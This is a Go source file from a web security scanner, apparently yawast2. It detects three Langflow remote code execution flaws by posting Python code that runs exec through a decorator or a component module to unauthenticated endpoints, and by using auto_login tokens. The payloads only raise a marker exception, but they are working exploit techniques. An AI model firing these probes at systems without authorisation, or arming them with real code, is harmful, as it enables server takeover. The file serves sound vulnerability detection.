package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Langflow{}) }

const (
	ruleLangflowValidate = "app.langflow.cve-2025-3248"
	ruleLangflowPublic   = "app.langflow.cve-2026-33017"
	ruleLangflowAutoCode = "app.langflow.cve-2026-0770"
)

// Langflow checks Langflow for CVE-2025-3248 (before 1.3.0):
// /api/v1/validate/code, which needs no credentials, compiles the posted
// function definitions and runs them, and Python runs a definition's
// decorators and default arguments as it defines it: anyone runs code on
// the server. Exploited widely (CISA KEV).
//
// It reads /api/v1/version (Langflow and its version); where that doesn't
// rule it out, it posts a function whose decorator raises an exception
// holding a random marker and a product: the marker and product in the
// errors returned mean the decorator ran. It runs nothing else.
// Validated on 1.2.0 and 1.3.0 in test/labs/langflow.
//
// CVE-2026-33017 (through 1.8.2): the public flow build
// (/api/v1/build_public_tmp/<flow>/flow), which needs no credentials, takes
// a "data" flow definition in place of the stored one, and a custom
// component's code runs as Langflow loads it. At --level intrusive, where
// /api/v1/auto_login hands out a token (as Langflow ships), it creates a
// public flow named yawast-<random>, posts its build, without
// credentials, a component whose module raises an exception holding a
// marker and a product, reads the build's events (with the token), and
// deletes the flow. The marker and product in an error event are the
// finding. 1.9.0 builds the stored flow.
//
// CVE-2026-0770: anyone whom /api/v1/auto_login signs in (as Langflow
// ships, with no API key asked) has /api/v1/validate/code run their code.
// Where auto_login hands out a token, it posts the same function with it:
// the marker and product in the errors are the finding. Releases reported
// fixed (after 1.7.3) still run it in test/labs/langflow (1.8.1, 1.9.0):
// auto-login itself is the exposure, so the release isn't held against it.
type Langflow struct{}

func (Langflow) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.langflow",
		Name: "Langflow runs posted code (CVE-2025-3248, CVE-2026-33017)",
		Description: "On Langflow (its version endpoint), posts /api/v1/validate/code a function whose decorator raises " +
			"an exception holding a marker and a product: both in the errors returned mean posted code runs. Nothing " +
			"else runs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Intrusive, Adds: "Where auto_login hands out a token, creates a public " +
			"flow (yawast-<random>), builds it without credentials with a component that raises an exception holding a " +
			"product (CVE-2026-33017), and deletes the flow."}},
		Tags:  []string{"apps", "langflow", "python", "ai", "rce"},
		Rules: []string{ruleLangflowValidate, ruleLangflowPublic, ruleLangflowAutoCode},
	}
}

func (Langflow) Run(ctx context.Context, env *engine.Env) error {
	vx, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/api/v1/version"}).String())
	if err != nil || vx.Response.StatusCode != http.StatusOK {
		return nil
	}
	var v struct {
		Version string `json:"version"`
		Package string `json:"package"`
	}
	if json.Unmarshal(vx.Body, &v) != nil || v.Package != "Langflow" {
		return nil
	}
	if env.Allows(engine.Intrusive) {
		langflowPublic(ctx, env, v.Version)
	}
	langflowAutoLogin(ctx, env, v.Version)
	if pv, ok := versions.ParseVersion(v.Version); ok {
		fixed, _ := versions.ParseVersion("1.3.0")
		if versions.Compare(pv, fixed) >= 0 {
			env.Note("Langflow " + v.Version + " is 1.3.0 or later: CVE-2025-3248 not tried")
			return nil
		}
	}
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m) + "-"
	a, b := airflowFactor(), airflowFactor()
	code := fmt.Sprintf("@exec(\"raise Exception('%s'+str(%d*%d))\")\ndef yawast():\n  pass\n", marker, a, b)
	body, _ := json.Marshal(map[string]string{"code": code})
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/api/v1/validate/code"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	ex, err := env.HTTP.Do(req)
	want := marker + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = code
	ev.Highlight = want
	ev.Data = map[string]string{"version": v.Version,
		"shown": "the function's decorator ran as it was defined: the errors returned held the exception it raised, " +
			"with the product it computed"}
	env.Emit(finding.Finding{RuleID: ruleLangflowValidate, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "code", ParameterIn: "body"},
		Evidence: ev})
	return nil
}

// langflowCall sends method path with body (JSON) and headers.
func langflowCall(ctx context.Context, env *engine.Env, method, path string, body any, headers map[string]string) *httpx.Exchange {
	var rd io.Reader
	if body != nil {
		b, _ := json.Marshal(body)
		rd = bytes.NewReader(b)
	}
	req, err := http.NewRequestWithContext(ctx, method, env.Target.ResolveReference(&url.URL{Path: path}).String(), rd)
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	return ex
}

// langflowPublic is CVE-2026-33017's probe (intrusive: a flow is made and
// deleted).
func langflowPublic(ctx context.Context, env *engine.Env, version string) {
	login := langflowCall(ctx, env, http.MethodGet, "/api/v1/auto_login", nil, nil)
	var t struct {
		Token string `json:"access_token"`
	}
	if login == nil || login.Response.StatusCode != http.StatusOK || json.Unmarshal(login.Body, &t) != nil || t.Token == "" {
		return // auto_login off: no public flow to build
	}
	bearer := map[string]string{"Authorization": "Bearer " + t.Token}
	created := langflowCall(ctx, env, http.MethodPost, "/api/v1/flows/", map[string]any{
		"name": "yawast-" + strings.ToLower(inject.Letters(10)), "data": map[string]any{"nodes": []any{}, "edges": []any{}},
		"access_type": "PUBLIC"}, bearer)
	var f struct {
		ID string `json:"id"`
	}
	if created == nil || created.Response.StatusCode >= 300 || json.Unmarshal(created.Body, &f) != nil || f.ID == "" {
		return
	}
	defer langflowCall(context.WithoutCancel(ctx), env, http.MethodDelete, "/api/v1/flows/"+url.PathEscape(f.ID), nil, bearer)
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m) + "-"
	a, b := airflowFactor(), airflowFactor()
	code := fmt.Sprintf("from lfx.custom import Component\n\n_x = exec(\"raise Exception('%s'+str(%d*%d))\")\n\n"+
		"class YawastProbe(Component):\n    display_name = \"yawast\"\n    def build(self) -> None:\n        pass\n", marker, a, b)
	node := map[string]any{"id": "CustomComponent-yawast", "type": "genericNode", "data": map[string]any{
		"id": "CustomComponent-yawast", "type": "CustomComponent", "node": map[string]any{
			"template":     map[string]any{"code": map[string]any{"type": "str", "value": code}, "_type": "Component"},
			"base_classes": []any{}, "display_name": "yawast", "outputs": []any{}}}}
	client := map[string]string{"Cookie": "client_id=yawast-" + hex.EncodeToString(m)}
	build := langflowCall(ctx, env, http.MethodPost, "/api/v1/build_public_tmp/"+url.PathEscape(f.ID)+"/flow",
		map[string]any{"data": map[string]any{"nodes": []any{node}, "edges": []any{}}}, client)
	var j struct {
		Job string `json:"job_id"`
	}
	if build == nil || build.Response.StatusCode != http.StatusOK || json.Unmarshal(build.Body, &j) != nil || j.Job == "" {
		return
	}
	want := marker + strconv.FormatInt(a*b, 10)
	headers := map[string]string{"Cookie": client["Cookie"], "Authorization": bearer["Authorization"]}
	for _, p := range []string{"/api/v1/build_public_tmp/" + j.Job + "/events", "/api/v1/build/" + j.Job + "/events"} {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, env.Target.ResolveReference(&url.URL{Path: p, RawQuery: "event_delivery=polling"}).String(), nil)
		if err != nil {
			return
		}
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		events, err := env.HTTP.Do(req)
		if err != nil || !bytes.Contains(events.Body, []byte(want)) {
			continue
		}
		ev := build.Evidence()
		ev.Payload = code
		ev.Highlight = ""
		ev.Related = append(ev.Related, events.Exchange("The build's events: the exception the component raised"))
		ev.Data = map[string]string{"version": version, "found": want, "flow": f.ID + " (deleted after)",
			"shown": "the public flow build, posted without credentials, took the request's flow definition and loaded its " +
				"component, whose code raised an exception holding the product it computed"}
		env.Emit(finding.Finding{RuleID: ruleLangflowPublic, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/api/v1/build_public_tmp/" + f.ID + "/flow"}).String(),
				Method: http.MethodPost, Parameter: "data", ParameterIn: "body"}, Evidence: ev})
		return
	}
}

// langflowAutoLogin is CVE-2026-0770's probe: the validation proof, with a
// token /api/v1/auto_login hands to anyone.
func langflowAutoLogin(ctx context.Context, env *engine.Env, version string) {
	login := langflowCall(ctx, env, http.MethodGet, "/api/v1/auto_login", nil, nil)
	var t struct {
		Token string `json:"access_token"`
	}
	if login == nil || login.Response.StatusCode != http.StatusOK || json.Unmarshal(login.Body, &t) != nil || t.Token == "" {
		return
	}
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m) + "-"
	a, b := airflowFactor(), airflowFactor()
	code := fmt.Sprintf("@exec(\"raise Exception('%s'+str(%d*%d))\")\ndef yawast():\n  pass\n", marker, a, b)
	ex := langflowCall(ctx, env, http.MethodPost, "/api/v1/validate/code", map[string]string{"code": code},
		map[string]string{"Authorization": "Bearer " + t.Token})
	want := marker + strconv.FormatInt(a*b, 10)
	if ex == nil || !bytes.Contains(ex.Body, []byte(want)) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = "Authorization: Bearer <a token from /api/v1/auto_login>\n" + code
	ev.Highlight = want
	ev.Data = map[string]string{"version": version, "shown": "/api/v1/auto_login signed yawast in without credentials, and " +
		"with its token /api/v1/validate/code ran the function's decorator: the errors held the product it computed"}
	ev.Related = append(ev.Related, login.Exchange("The token auto_login handed out"))
	env.Emit(finding.Finding{RuleID: ruleLangflowAutoCode, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: ex.Request.URL.String(), Method: http.MethodPost, Parameter: "code", ParameterIn: "body"},
		Evidence: ev})
}
